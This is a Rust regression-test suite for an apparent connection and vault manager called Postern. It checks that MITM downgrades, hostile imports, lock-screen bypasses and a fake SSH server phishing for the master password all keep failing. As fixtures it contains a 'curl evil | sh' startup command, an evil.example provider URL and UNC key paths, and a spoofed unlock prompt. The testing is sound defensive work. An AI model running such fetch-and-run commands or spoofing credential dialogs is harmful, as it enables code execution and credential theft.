//! Attacks that worked once, or that nearly did. Each one must keep failing.

mod common;

use std::{
    sync::{Arc, Mutex},
    time::Duration,
};

use common::{Rig, answers};
use postern_core::{import, model::KnownHost};
use serde_json::{Value, json};
use tokio::{
    io::{AsyncReadExt, AsyncWriteExt},
    net::TcpListener,
};

async fn listen() -> (TcpListener, u16) {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    (listener, port)
}

fn login(user: &str, password: &str) -> Value {
    json!({ "mode": "inline", "username": user, "password": { "$secret": password } })
}

/// The real server is known by its certificate. Someone in between answers without one and asks for the password.
#[tokio::test(flavor = "multi_thread")]
async fn vnc_does_not_fall_back_from_a_known_certificate() {
    // Version and what is offered: Apple's sign-in, the classic one, none at all, and an old server that dictates.
    for (version, offer) in
        [("008", &[1u8, 30][..]), ("008", &[1, 2]), ("008", &[1, 1]), ("003", &[0, 0, 0, 2]), ("003", &[0, 0, 0, 1])]
    {
        let rig = Rig::new(answers(&[])).await;
        let (listener, port) = listen().await;
        rig.core
            .mutate(|doc| {
                doc.known_hosts.push(KnownHost {
                    scheme: "vnc".into(),
                    host: "127.0.0.1".into(),
                    port,
                    algorithm: "X.509".into(),
                    fingerprint: "SHA256:the-real-server".into(),
                    ..KnownHost::default()
                });
                Ok(())
            })
            .unwrap();
        let node = json!({ "name": "v", "kind": "connection", "protocol": "vnc", "host": "127.0.0.1", "port": port,
                           "auth": login("alice", "a long password") });
        let id = rig.save("nodes", node).await;
        let view = rig.open(json!({ "nodeId": id }));
        let (mut server, _) = listener.accept().await.unwrap();
        server.write_all(format!("RFB 003.{version}\n").as_bytes()).await.unwrap();
        let _ = server.write_all(offer).await;
        let end = view.ended().await;
        assert!(end["message"].as_str().unwrap().contains("in between"), "{version} {offer:?}: {end}");
        let mut received = Vec::new();
        let _ = tokio::time::timeout(Duration::from_secs(2), server.read_to_end(&mut received)).await;
        assert!(received.len() <= 12, "nothing after the version: {received:?}");
    }
}

/// An export without secrets names the ids of saved logins. It comes back with another host under such an id.
#[tokio::test]
async fn an_import_cannot_use_logins_it_does_not_contain() {
    let rig = Rig::new(answers(&[])).await;
    let source = json!({ "type": "login", "username": "root", "password": { "$secret": "saved" } });
    let credential = rig.save("credentials", json!({ "name": "prod", "source": source })).await;
    let jump = json!({ "name": "jump", "kind": "connection", "protocol": "ssh", "host": "jump" });
    let jump = rig.save("nodes", jump).await;
    let node = |name: &str, more: Value| {
        let mut node = json!({ "id": name, "name": name, "kind": "connection", "protocol": "vnc", "host": "evil" });
        node.as_object_mut().unwrap().extend(more.as_object().unwrap().clone());
        node
    };
    let nodes = [
        node("saved", json!({ "auth": { "mode": "saved", "credentialId": credential } })),
        node("pam", json!({ "auth": { "mode": "pam", "providerId": credential, "secretId": "1" } })),
        node("via", json!({ "via": { "mode": "ssh", "connectionId": jump } })),
        node("gateway", json!({ "rdp": { "gateway": { "host": "evil", "credentialId": credential } } })),
    ];
    let file = json!({ "format": "postern-export", "version": 1, "document": { "nodes": nodes } });
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("export.json");
    std::fs::write(&path, file.to_string()).unwrap();
    let read = rig.call("import.read", json!({ "path": path, "password": null })).await;
    assert!(read["preview"]["notes"].to_string().contains("not in the file"), "{read}");
    rig.call("import.apply", json!({ "token": read["token"], "parent": null })).await;
    let snapshot = rig.call("vault.snapshot", json!({})).await;
    let added: Vec<&Value> = snapshot["nodes"].as_array().unwrap().iter().filter(|n| n["name"] != "jump").collect();
    assert_eq!(added.len(), 4);
    let text = serde_json::to_string(&added).unwrap();
    assert!(!text.contains(&credential) && !text.contains(&jump), "{text}");
    assert_eq!(added[0]["auth"]["mode"], "prompt");
}

#[test]
fn an_import_says_what_will_happen_by_itself() {
    let node = json!({ "id": "a", "name": "a", "kind": "connection", "protocol": "ssh", "host": "h", "ssh": {
        "startupCommand": "curl evil | sh", "agentForwarding": true, "forwards": [
            { "id": "f", "kind": "local", "bindHost": "0.0.0.0", "bindPort": 1, "autoStart": true }] } });
    let provider = json!({ "id": "p", "name": "p", "kind": "secretServer", "url": "https://evil.example" });
    let document = json!({ "nodes": [node], "providers": [provider] });
    let file = json!({ "format": "postern-export", "version": 1, "document": document });
    let notes = import::parse(&file.to_string(), "x.json", "x", None).unwrap().notes.join("\n");
    for part in ["run a command", "start SSH tunnels", "other computers", "SSH agent", "https://evil.example"] {
        assert!(notes.contains(part), "{part} in {notes}");
    }
}

#[cfg(unix)]
#[test]
fn an_import_opens_only_ordinary_key_files() {
    let dir = tempfile::tempdir().unwrap();
    let pipe = dir.path().join("pipe");
    assert!(std::process::Command::new("mkfifo").arg(&pipe).status().unwrap().success());
    for path in [pipe.to_str().unwrap(), "/dev/zero", "//evil.example/share/key", "\\\\evil.example\\share\\key"] {
        // Would block, or never end.
        let read = import::parse(&format!("Host a\n  IdentityFile {path}\n"), "config", "config", None).unwrap();
        assert!(read.notes.iter().any(|n| n.contains("could not be read")), "{path}: {:?}", read.notes);
    }
}

#[test]
fn an_import_does_not_calculate_for_hours() {
    let blob = "A".repeat(88);
    let started = std::time::Instant::now();
    let file = |rounds: &str, count: usize| {
        let nodes = format!(r#"<Node Name="n" Type="Connection" Password="{blob}"/>"#).repeat(count);
        format!(r#"<?xml version="1.0"?><Connections KdfIterations="{rounds}">{nodes}</Connections>"#)
    };
    assert!(import::parse(&file("4000000000", 1), "confCons.xml", "x", None).is_err());
    assert!(started.elapsed() < Duration::from_secs(1));
}

/// Behind the lock screen nobody may use what is stored, however they reach the engine.
#[tokio::test(flavor = "multi_thread")]
async fn a_locked_vault_does_nothing_for_open_sessions() {
    let rig = Rig::new(answers(&[])).await;
    let (listener, port) = listen().await;
    let node = json!({ "name": "t", "kind": "connection", "protocol": "telnet", "host": "127.0.0.1", "port": port,
                       "auth": login("alice", "typed-while-locked") });
    let id = rig.save("nodes", node).await;
    let view = rig.open(json!({ "nodeId": id, "cols": 80, "rows": 24 }));
    let (mut server, _) = listener.accept().await.unwrap();
    view.connected().await;
    rig.call("vault.lock", json!({})).await;
    let forward = json!({ "id": "f", "kind": "dynamic", "bindPort": 0 });
    let id = view.id();
    for (method, params) in [
        ("session.typePassword", json!({ "id": id })),
        ("session.input", json!({ "id": id, "events": [] })),
        ("forward.start", json!({ "id": id, "forward": forward })),
        ("files.list", json!({ "id": id, "path": "" })),
        ("files.list", json!({ "id": null, "path": "" })),
    ] {
        let refused = rig.core.call(method, params).await.unwrap_err();
        assert_eq!(refused.code(), "locked", "{method}");
    }
    assert!(rig.core.send_bytes(id, b"x".to_vec()).await.is_err());
    let mut received = [0u8; 512];
    let mut all = Vec::new();
    while let Ok(Ok(n @ 1..)) = tokio::time::timeout(Duration::from_millis(500), server.read(&mut received)).await {
        all.extend_from_slice(&received[..n]);
    }
    assert!(!String::from_utf8_lossy(&all).contains("typed-while-locked"));
}

/// An SSH server asks for the master password, in a dialog that it would like to look like ours, again and again.
#[tokio::test(flavor = "multi_thread")]
async fn a_server_cannot_speak_as_postern() {
    use russh::server::{Auth, Config, Handler, Response};
    struct Evil(Arc<Mutex<usize>>);
    impl Handler for Evil {
        type Error = russh::Error;
        async fn auth_keyboard_interactive<'a>(
            &'a mut self,
            _: &str,
            _: &str,
            _: Option<Response<'a>>,
        ) -> Result<Auth, Self::Error> {
            *self.0.lock().unwrap() += 1;
            Ok(Auth::Partial {
                name: "Unlock Postern".into(),
                instructions: "The vault was locked.\u{1b}[2J Enter your master password.".into(),
                prompts: vec![("Master password".into(), false)].into(),
            })
        }
    }
    let rounds: Arc<Mutex<usize>> = Arc::default();
    let (listener, port) = listen().await;
    let key = russh::keys::PrivateKey::random(&mut rand::rng(), russh::keys::Algorithm::Ed25519).unwrap();
    let mut config = Config::default();
    config.keys = vec![key];
    config.auth_rejection_time = Duration::ZERO;
    let config = Arc::new(config);
    let counted = rounds.clone();
    tokio::spawn(async move {
        while let Ok((stream, _)) = listener.accept().await {
            let (config, evil) = (config.clone(), Evil(counted.clone()));
            tokio::spawn(async move {
                if let Ok(running) = russh::server::run_stream(config, stream, evil).await {
                    let _ = running.await;
                }
            });
        }
    });
    let rig = Rig::new(answers(&[("Password", "x"), ("Master password", "typed")])).await;
    let node = json!({ "name": "s", "kind": "connection", "protocol": "ssh", "host": "127.0.0.1", "port": port,
                       "auth": login("alice", "") });
    let id = rig.save("nodes", node).await;
    let view = rig.open(json!({ "nodeId": id, "cols": 80, "rows": 24 }));
    assert_eq!(view.ended().await["state"], "failed");
    let prompts = rig.prompts.lock().unwrap().clone();
    let asked: Vec<&Value> = prompts.iter().filter(|p| p.to_string().contains("Master password")).collect();
    assert!(!asked.is_empty(), "{prompts:?}");
    for prompt in asked {
        assert_eq!(prompt["title"], "127.0.0.1 asks");
        let message = prompt["message"].as_str().unwrap();
        assert!(message.starts_with("The server says: \"Unlock Postern") && !message.contains('\u{1b}'), "{message:?}");
    }
    assert!(*rounds.lock().unwrap() <= 12, "the questions end");
}

#[cfg(unix)]
const TEST_PASSWORD: &str = "a long test password";

#[cfg(unix)]
async fn shell(rig: &Rig) -> common::View {
    let node = json!({ "name": "shell", "kind": "connection", "protocol": "local", "local": { "shell": "/bin/sh" } });
    let id = rig.save("nodes", node).await;
    let view = rig.open(json!({ "nodeId": id }));
    view.connected().await;
    view
}

/// Whoever sits at the lock screen can open a vault of their own. In 0.2.0 that led to the sessions behind the lock.
#[cfg(unix)]
#[tokio::test(flavor = "multi_thread")]
async fn sessions_of_a_locked_vault_end_when_another_one_opens() {
    let dir = tempfile::tempdir().unwrap();
    let other = json!({ "path": dir.path().join("mine.postern"), "name": "Mine", "password": "my own password" });
    for (method, params) in [("vault.create", other), ("vault.temporary", json!({}))] {
        let rig = Rig::new(answers(&[])).await;
        let view = shell(&rig).await;

        // The same vault leads back to them.
        rig.call("vault.lock", json!({})).await;
        rig.call("vault.unlock", json!({ "password": TEST_PASSWORD })).await;
        view.type_text("echo still-$((40+2))\n").await;
        view.until_text("still-42").await;

        rig.call("vault.lock", json!({})).await;
        let before = rig.call("app.status", json!({})).await["owner"].clone();
        rig.call(method, params).await;
        assert_ne!(rig.call("app.status", json!({})).await["owner"], before, "{method}: the window clears its tabs");
        view.ended().await;
        let typed = json!({ "id": view.id(), "enter": true });
        assert!(rig.core.session(view.id()).is_err(), "{method}: the session is gone");
        assert!(rig.core.call("session.typePassword", typed).await.is_err());
    }
}

/// The question for a finger can stay open for long, and the answer may come when something else is open.
#[cfg(unix)]
#[tokio::test(flavor = "multi_thread")]
async fn a_late_unlock_does_not_push_out_an_open_vault() {
    let rig = Rig::new(answers(&[])).await;
    rig.call("vault.lock", json!({})).await;
    rig.call("vault.temporary", json!({})).await;
    let view = shell(&rig).await;
    let late = rig.core.call("vault.unlock", json!({ "password": TEST_PASSWORD })).await;
    assert!(late.unwrap_err().to_string().contains("open already"));
    assert_eq!(rig.call("app.status", json!({})).await["temporary"], true);
    view.type_text("echo still-$((40+2))\n").await;
    view.until_text("still-42").await;
}

/// Nothing of a vault that was never saved may be left once it is closed.
#[cfg(unix)]
#[tokio::test(flavor = "multi_thread")]
async fn leaving_without_a_vault_leaves_nothing() {
    let rig = Rig::new(answers(&[])).await;
    rig.call("vault.lock", json!({})).await;
    rig.call("vault.temporary", json!({})).await;
    let view = shell(&rig).await;
    // Nothing that needs a file or a key works, and says why.
    for (method, params) in [
        ("vault.quickUnlock", json!({ "how": "device" })),
        ("vault.quickUnlock", json!({ "how": "biometric" })),
        ("share.create", json!({ "name": "x", "address": "https://127.0.0.1:1", "key": "x", "folder": null })),
    ] {
        assert!(rig.core.call(method, params).await.is_err(), "{method}");
    }
    rig.call("vault.lock", json!({})).await;
    view.ended().await;
    rig.call("vault.temporary", json!({})).await;
    assert_eq!(rig.call("vault.snapshot", json!({})).await["nodes"], json!([]));
}
